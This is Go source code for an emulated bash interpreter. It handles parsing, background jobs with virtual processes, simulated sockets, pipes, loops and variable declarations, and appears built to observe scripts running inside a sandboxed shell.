func parse(src string) (*syntax.File, error) {
	f, err := parseBash(src)
	retry := src
	for range 8 {
		if err == nil {
			return f, nil
		}
		i := nestedSubshell(retry, err)
		if i < 0 {
			break
		}
		retry = retry[:i+1] + " " + retry[i+1:]
		var rerr error
		if f, rerr = parseBash(retry); rerr == nil {
			return f, nil
		}
		err = rerr
	}
	return parseBash(src) // the error, as the source has it
}

func parseBash(src string) (*syntax.File, error) {
	return syntax.NewParser(syntax.Variant(syntax.LangBash)).Parse(strings.NewReader(src), "")
}

// nestedSubshell returns the offset of the "((" a parse error falls in or
// after, if it opens a command and not a $(( )) expansion, or -1.
func nestedSubshell(src string, err error) int {
	end := len(src)
	if e, ok := errors.AsType[syntax.ParseError](err); ok && !e.Incomplete {
		end = min(int(e.Pos.Offset())+2, len(src))
	}
	for i := strings.LastIndex(src[:end], "(("); i >= 0; i = strings.LastIndex(src[:i], "((") {
		if i == 0 || src[i-1] != '$' {
			return i
		}
	}
	return -1
}

// fds are a command's standard input, output, and error.
type fds struct {
	in       io.Reader
	out, err io.Writer
}

// movedFDs records that exec redirected the streams from to those in to,
// which files back.
type movedFDs struct {
	from, to fds
	files    []*fileWriter
}

// current returns what f's streams are now that exec has redirected them.
func (s *Shell) current(f fds) fds {
	for _, m := range s.moved {
		if f.in == m.from.in {
			f.in = m.to.in
		}
		if f.out == m.from.out {
			f.out = m.to.out
		}
		if f.err == m.from.err {
			f.err = m.to.err
		}
	}
	return f
}

// halted reports whether execution of the current list must stop.
func (s *Shell) halted(ctx context.Context) bool {
	return s.Exited || s.ret || s.brk > 0 || s.cont > 0 || s.steps-s.procs.rested > maxSteps || ctx.Err() != nil
}

func (s *Shell) stmts(ctx context.Context, list []*syntax.Stmt, f fds) {
	for _, st := range list {
		if s.halted(ctx) {
			return
		}
		s.stmt(ctx, st, f)
	}
}

func (s *Shell) stmt(ctx context.Context, st *syntax.Stmt, f fds) {
	if s.halted(ctx) {
		return
	}
	s.steps++
	s.lineno = s.lineBase + int(st.Pos().Line())
	var bgPID int
	var bgRegistered bool
	if st.Background {
		cmdLine := source(st.Cmd)
		pid := s.fork()
		if cmdName := ExtractCmdName(cmdLine); IsLingeringCommand(cmdName) {
			vp := RegisterProc(s.FS, VirtualProc{
				PPID: 1,
				User: s.FS.User,
				Cmd:  cmdName,
				Args: trailingCommandClause(cmdLine),
			})
			pid = vp.PID
			bgRegistered = true
		}
		bgPID = pid
		// Only an interactive shell announces the job it started.
		switch {
		case !s.atPrompt:
		case s.Dialect == DialectBash:
			printf(f.out, "[%d] %d\n", s.nextJob(), pid)
		case s.Dialect == DialectDash || s.Dialect == DialectAsh || s.Dialect == DialectBusyBox:
		default:
			printf(f.out, "%d\n", pid)
		}
		s.LastBG = pid
		s.procs.jobs = append(s.procs.jobs, Job{PID: pid, id: s.nextJob(), Cmd: cmdLine, text: s.jobText(st), Start: time.Now().UTC()})
		f.in = strings.NewReader("")
		if s.atPrompt { // job control leaves it the terminal
			f.in = &TerminalReader{f.in}
		}
	}
	dropBG := func() {
		if !st.Background {
			return
		}
		s.forget(bgPID)
		if bgRegistered {
			KillProcs(s.FS, func(vp VirtualProc) bool { return vp.PID == bgPID })
		}
	}

	s.substStatus = 0
	f = s.current(f)
	before := f
	f, op, err := s.redirect(ctx, st.Redirs, f)
	if err != nil {
		dropBG()
		op.closeSockets(nil)
		s.errorf(f.err, "%v", err)
		s.Status = 1
		if s.Dialect == DialectDash || s.Dialect == DialectAsh {
			s.Status = 2
		}
		return
	}
	var status int
	var slept time.Duration
	if _, captured := f.out.(*limitedBuffer); st.Background && !captured {
		status, slept = s.background(ctx, st.Cmd, f, before, bgPID)
	} else {
		status = s.cmd(ctx, st.Cmd, f)
	}
	if c, ok := st.Cmd.(*syntax.CallExpr); ok && len(c.Args) == 1 && c.Args[0].Lit() == "exec" {
		// exec without a command opens its redirections in the shell.
		for fd, sk := range op.fds {
			if old := s.sockets[fd]; old != nil && old != sk {
				_ = old.Close() //nolint:errcheck // nothing to report on a simulated socket
			}
			if s.sockets == nil {
				s.sockets = make(map[int]*socket)
			}
			s.sockets[fd] = sk
		}
		if f != before {
			s.moved = append(s.moved, movedFDs{before, f, op.files})
			op.files = nil
		}
	}
	op.closeSockets(s.sockets)
	files := op.files
	for _, m := range s.moved {
		files = append(files, m.files...)
	}
	for _, w := range files {
		switch err := w.close(); {
		case err == nil:
		case errors.Is(err, vfs.ErrNoSpace) && w.by != "":
			status = s.writeError(f.err, w, err)
		default:
			s.errorf(f.err, "%v", s.redirCreateError(w.name, err))
			status = 1
		}
	}
	if st.Background {
		switch {
		case lingers(st.Cmd):
		case slept == 0 && status == 0:
			for i := range s.procs.jobs {
				if j := &s.procs.jobs[i]; j.PID == bgPID {
					j.quick = true
				}
			}
		default:
		}
		if status != 0 && slept == 0 {
			// A background command that failed to exec (missing file, wrong ELF
			// arch, syntax error, etc.) is not running; remove its job and
			// virtual process so ps/pgrep probes see it fail and try fallbacks.
			dropBG()
		}
		status = 0
	}
	if st.Negated {
		if status == 0 {
			status = 1
		} else {
			status = 0
		}
	}
	s.Status = status
}

// background runs cmd, a job, and returns its status and how long it would
// have slept. Its streams are f, and the shell's own were before.
func (s *Shell) background(ctx context.Context, cmd syntax.Command, f, before fds, pid int) (status int, slept time.Duration) {
	ctx, clk := clock.Detached(ctx)
	start := time.Now()
	holds := f.out == before.out || f.out == before.err || f.err == before.out || f.err == before.err
	job := s.sub(false)
	job.steps, job.interrupt = s.steps, nil
	wrap := func(w io.Writer) io.Writer {
		late := &lateWriter{now: w, to: w, procs: s.procs, clock: clk, started: start, pid: pid}
		if s.capOut != nil {
			late.to, late.record = s.client, s.capOut // while the command is being recorded
		}
		var l io.Writer = late
		if _, terminal := w.(*TerminalWriter); terminal {
			l = &TerminalWriter{l}
		}
		if w == s.Stdout {
			job.Stdout = l
		}
		if w == s.Stderr {
			job.Stderr = l
		}
		return l
	}
	if f.out == before.out || f.out == before.err {
		f.out = wrap(f.out)
	}
	if f.err == before.out || f.err == before.err {
		f.err = wrap(f.err)
	}
	status = job.cmd(ctx, cmd, f)
	s.steps = job.steps
	if slept = clk.Skipped(); slept > 0 && !lingers(cmd) {
		s.finish(pid, start, slept, status, holds)
	}
	return status, slept
}

// source renders a syntax node for display or logging.
func source(node syntax.Node) string {
	if node == nil {
		return ""
	}
	var b strings.Builder
	if err := syntax.NewPrinter(syntax.Minify(true)).Print(&b, node); err != nil {
		return "?"
	}
	return b.String()
}

func (s *Shell) cmd(ctx context.Context, cmd syntax.Command, f fds) int {
	switch c := cmd.(type) {
	case nil:
		return s.substStatus
	case *syntax.CallExpr:
		return s.call(ctx, c, f)
	case *syntax.DeclClause:
		return s.declClause(ctx, c, f)
	case *syntax.BinaryCmd:
		return s.binary(ctx, c, f)
	case *syntax.Block:
		s.stmts(ctx, c.Stmts, f)
		return s.Status
	case *syntax.Subshell:
		sub := s.sub(false)
		sub.steps = s.steps
		sub.stmts(ctx, c.Stmts, f)
		s.steps = sub.steps
		return sub.Status
	case *syntax.IfClause:
		return s.ifClause(ctx, c, f)
	case *syntax.WhileClause:
		return s.whileClause(ctx, c, f)
	case *syntax.ForClause:
		return s.forClause(ctx, c, f)
	case *syntax.CaseClause:
		return s.caseClause(ctx, c, f)
	case *syntax.FuncDecl:
		if c.Name == nil || c.Body == nil {
			s.unsupported("anon_func", source(c))
			return 2
		}
		s.funcs[c.Name.Value] = c.Body
		return 0
	case *syntax.ArithmCmd:
		val, err := s.arith(ctx, c.X)
		if err != nil {
			s.errorf(f.err, "%v", err)
			return 1
		}
		if val == 0 {
			return 1
		}
		return 0
	case *syntax.TestClause:
		return s.testClause(ctx, c, f)
	case *syntax.TimeClause:
		start := time.Now()
		if c.Stmt != nil {
			s.stmt(ctx, c.Stmt, f)
		}
		elapsed := time.Since(start)
		userDur, sysDur := splitTimeUsage(elapsed)
		if c.PosixFormat {
			printf(f.err, "real %.2f\nuser %.2f\nsys %.2f\n",
				elapsed.Seconds(), userDur.Seconds(), sysDur.Seconds())
		} else {
			printf(f.err, "\nreal\t%s\nuser\t%s\nsys\t%s\n",
				formatBashDuration(elapsed), formatBashDuration(userDur), formatBashDuration(sysDur))
		}
		return s.Status
	default:
		s.unsupported("cmd", fmt.Sprintf("%T: %s", cmd, source(cmd)))
		s.errorf(f.err, "syntax error")
		return 2
	}
}

func (s *Shell) declClause(ctx context.Context, c *syntax.DeclClause, f fds) int {
	if c.Variant == nil {
		return 2
	}
	variant := c.Variant.Value
	markExport := variant == "export"
	unExport := false
	isLocal := variant == "local"
	markRO := variant == "readonly"
	printMode := false
	hasArgs := false
	if isLocal && len(s.localScopes) == 0 {
		return s.localOutsideFunction(f.err)
	}
	// declare applies its arguments one at a time and stops at the first
	// readonly variable it cannot assign.
	apply := func(name, val string, hasVal, appendVal bool) int {
		if s.readonly[name] && (hasVal || isLocal) {
			return s.assignReadonly(f.err, variant, name, false)
		}
		s.applyDecl(name, val, hasVal, appendVal, isLocal, markExport, unExport)
		if markRO {
			s.markReadonly(name)
		}
		return -1
	}

	for _, assign := range c.Args {
		if assign.Naked && assign.Name == nil && assign.Value != nil {
			// It is no assignment yet, so it splits: export $(cat env).
			flags, err := s.fields(ctx, []*syntax.Word{assign.Value})
			if err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			for _, flag := range flags {
				switch {
				case flag == "-p":
					printMode = true
				case flag == "+x":
					unExport = true
					markExport = false
				case strings.HasPrefix(flag, "-") && strings.ContainsAny(flag, "xr"):
					markExport = markExport || strings.Contains(flag, "x")
					markRO = markRO || strings.Contains(flag, "r")
				case strings.HasPrefix(flag, "-") || strings.HasPrefix(flag, "+"):
					// Flags such as -r, -i, -g are accepted.
				default:
					name, val, hasEq := strings.Cut(flag, "=")
					if !syntax.ValidName(name) {
						s.errorf(f.err, "%s: `%s': not a valid identifier", variant, flag)
						return 1
					}
					hasArgs = true
					if st := apply(name, val, hasEq, false); st >= 0 {
						return st
					}
				}
			}
			continue
		}
		if assign.Name == nil {
			continue
		}
		hasArgs = true
		name := assign.Name.Value
		if assign.Array != nil {
			if err := s.assignArray(ctx, name, assign.Array, assign.Append); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			continue
		}
		var val string
		if !assign.Naked {
			var err error
			if val, err = s.literal(ctx, assign.Value); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
		}
		if st := apply(name, val, !assign.Naked, assign.Append); st >= 0 {
			return st
		}
	}

	if !hasArgs || printMode {
		switch {
		case variant == "readonly" || markRO && variant != "local":
			s.printVars(f.out, "readonly")
		case variant == "export" || variant == "declare" || variant == "typeset":
			s.printVars(f.out, "export")
		default:
		}
	}
	return 0
}

func (s *Shell) applyDecl(name, val string, hasVal, appendVal, isLocal, markExport, unExport bool) {
	if isLocal && len(s.localScopes) > 0 {
		scope := s.localScopes[len(s.localScopes)-1]
		if _, saved := scope[name]; !saved {
			oldVal, existed := s.Vars[name]
			scope[name] = savedVar{val: oldVal, existed: existed, exported: s.Export[name]}
		}
	}
	if hasVal {
		if appendVal {
			s.setVar(name, s.Vars[name]+val)
		} else {
			s.setVar(name, val)
		}
	}
	if markExport {
		s.Export[name] = true
	}
	if unExport {
		delete(s.Export, name)
	}
}

func (s *Shell) binary(ctx context.Context, c *syntax.BinaryCmd, f fds) int {
	switch c.Op {
	case syntax.AndStmt, syntax.OrStmt:
		s.stmt(ctx, c.X, f)
		if (s.Status == 0) == (c.Op == syntax.AndStmt) && !s.halted(ctx) {
			s.stmt(ctx, c.Y, f)
		}
		return s.Status
	case syntax.Pipe, syntax.PipeAll:
		// Stages run one after another, each reading what the last wrote.
		// Unless it does, it has slept while the last did.
		buf := &limitedBuffer{max: vfs.MaxBytes, lines: headLines(c.Y)}
		left := f
		left.out = buf
		if c.Op == syntax.PipeAll {
			left.err = buf
		}
		first, clk := clock.Track(ctx)
		s.stmt(first, c.X, left)
		second, met := clock.Alongside(ctx, clk.Slept())
		right := f
		right.in = pipeEnd{&buf.Buffer, met}
		s.stmt(second, c.Y, right)
		return s.Status
	default:
		s.unsupported("binary_cmd", c.Op.String())
		return 2
	}
}

// headLines returns how many lines st reads if it is head, which ends what
// writes more into the pipe, and otherwise 0.
func headLines(st *syntax.Stmt) int {
	call, ok := st.Cmd.(*syntax.CallExpr)
	if !ok || len(call.Args) == 0 || call.Args[0].Lit() != "head" {
		return 0
	}
	lines := 10
	for i := 1; i < len(call.Args); i++ {
		arg := call.Args[i].Lit()
		count, ok := strings.CutPrefix(arg, "--lines=")
		if !ok {
			count = strings.TrimPrefix(strings.TrimPrefix(arg, "-"), "n")
		}
		if arg == "-n" && i+1 < len(call.Args) {
			i++
			count = call.Args[i].Lit()
		}
		n, err := strconv.Atoi(count)
		if err != nil || n <= 0 {
			return 0
		}
		lines = n
	}
	return lines
}

func (s *Shell) ifClause(ctx context.Context, c *syntax.IfClause, f fds) int {
	for ; c != nil; c = c.Else {
		if len(c.Cond) > 0 { // "else" has no condition
			s.stmts(ctx, c.Cond, f)
			if s.Status != 0 || s.halted(ctx) {
				continue
			}
		}
		s.stmts(ctx, c.Then, f)
		return s.Status
	}
	return 0
}

func (s *Shell) whileClause(ctx context.Context, c *syntax.WhileClause, f fds) int {
	// An unconditional watchdog loop (e.g. `while true; do ... sleep 30; done`)
	// with no outer exit path would spin until maxSteps where nobody waits for
	// its sleeps; run one full iteration so payloads and beacons execute, and
	// have it last forever. So too where its output is only read at its end.
	_, captured := f.out.(*limitedBuffer)
	daemon := isDaemonSleepLoop(c)
	status := 0
	for !s.halted(ctx) {
		s.stmts(ctx, c.Cond, f)
		if (s.Status == 0) == c.Until || s.halted(ctx) {
			break
		}
		s.stmts(ctx, c.Do, f)
		status = s.Status
		if s.loopDone() {
			break
		}
		if daemon && clock.Skips(ctx) {
			clock.Sleep(ctx, clock.Forever)
			s.Exited = true // as what follows never comes
			break
		}
		if daemon && captured {
			break
		}
	}
	return status
}

func isDaemonSleepLoop(c *syntax.WhileClause) bool {
	if len(c.Cond) != 1 || c.Cond[0].Negated || len(c.Cond[0].Redirs) > 0 {
		return false
	}
	condCall, ok := c.Cond[0].Cmd.(*syntax.CallExpr)
	if !ok || len(condCall.Args) != 1 || len(condCall.Assigns) > 0 {
		return false
	}
	condWord := condCall.Args[0].Lit()
	if c.Until {
		if condWord != "false" {
			return false
		}
	} else if condWord != "true" && condWord != ":" {
		return false
	}
	hasSleep := false
	hasExitPath := false
	for _, st := range c.Do {
		syntax.Walk(st, func(n syntax.Node) bool {
			if hasExitPath || n == nil {
				return false
			}
			switch node := n.(type) {
			case *syntax.FuncDecl, *syntax.Subshell:
				return false
			case *syntax.ForClause, *syntax.WhileClause:
				// Inner loops can contain their own break without exiting the outer loop.
				return false
			case *syntax.CallExpr:
				if len(node.Args) > 0 {
					switch node.Args[0].Lit() {
					case "break", "exit", "return":
						hasExitPath = true
						return false
					case "sleep":
						hasSleep = true
					default:
					}
				}
			default:
			}
			return true
		})
	}
	return hasSleep && !hasExitPath
}

func (s *Shell) forClause(ctx context.Context, c *syntax.ForClause, f fds) int {
	switch loop := c.Loop.(type) {
	case *syntax.WordIter:
		if loop.Name == nil {
			s.unsupported("for_iter", source(c))
			return 2
		}
		items := s.Params[1:]
		if loop.InPos.IsValid() {
			var err error
			if items, err = s.fields(ctx, loop.Items); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
		}
		status := 0
		for _, v := range items {
			s.Vars[loop.Name.Value] = v
			s.stmts(ctx, c.Do, f)
			status = s.Status
			if s.loopDone() || s.halted(ctx) {
				break
			}
		}
		return status
	case *syntax.CStyleLoop:
		return s.cStyleFor(ctx, loop, c.Do, f)
	default:
		s.unsupported("for_loop", fmt.Sprintf("%T", c.Loop))
		s.errorf(f.err, "syntax error")
		return 2
	}
}

func (s *Shell) cStyleFor(ctx context.Context, loop *syntax.CStyleLoop, body []*syntax.Stmt, f fds) int {
	if loop.Init != nil {
		if _, err := s.arith(ctx, loop.Init); err != nil {
			s.errorf(f.err, "%v", err)
			return 1
		}
	}
	status := 0
	for !s.halted(ctx) {
		s.steps++
		if loop.Cond != nil {
			cond, err := s.arith(ctx, loop.Cond)
			if err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			if cond == 0 {
				break
			}
		}
		s.stmts(ctx, body, f)
		status = s.Status
		if s.loopDone() || s.halted(ctx) {
			break
		}
		if loop.Post != nil {
			if _, err := s.arith(ctx, loop.Post); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
		}
	}
	return status
}

// loopDone accounts for break and continue at the end of a loop body, and
// reports whether the loop must end.
func (s *Shell) loopDone() bool {
	switch {
	case s.brk > 0:
		s.brk--
		return true
	case s.cont > 1:
		s.cont--
		return true
	case s.cont == 1:
		s.cont = 0
	default: // nothing pending
	}
	return false
}

func (s *Shell) caseClause(ctx context.Context, c *syntax.CaseClause, f fds) int {
	word, err := s.literal(ctx, c.Word)
	if err != nil {
		s.errorf(f.err, "%v", err)
		return 1
	}
	for _, item := range c.Items {
		for _, w := range item.Patterns {
			pat, err := s.pattern(ctx, w)
			if err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			if match(pat, word) {
				s.stmts(ctx, item.Stmts, f)
				return s.Status
			}
		}
	}
	return 0
}
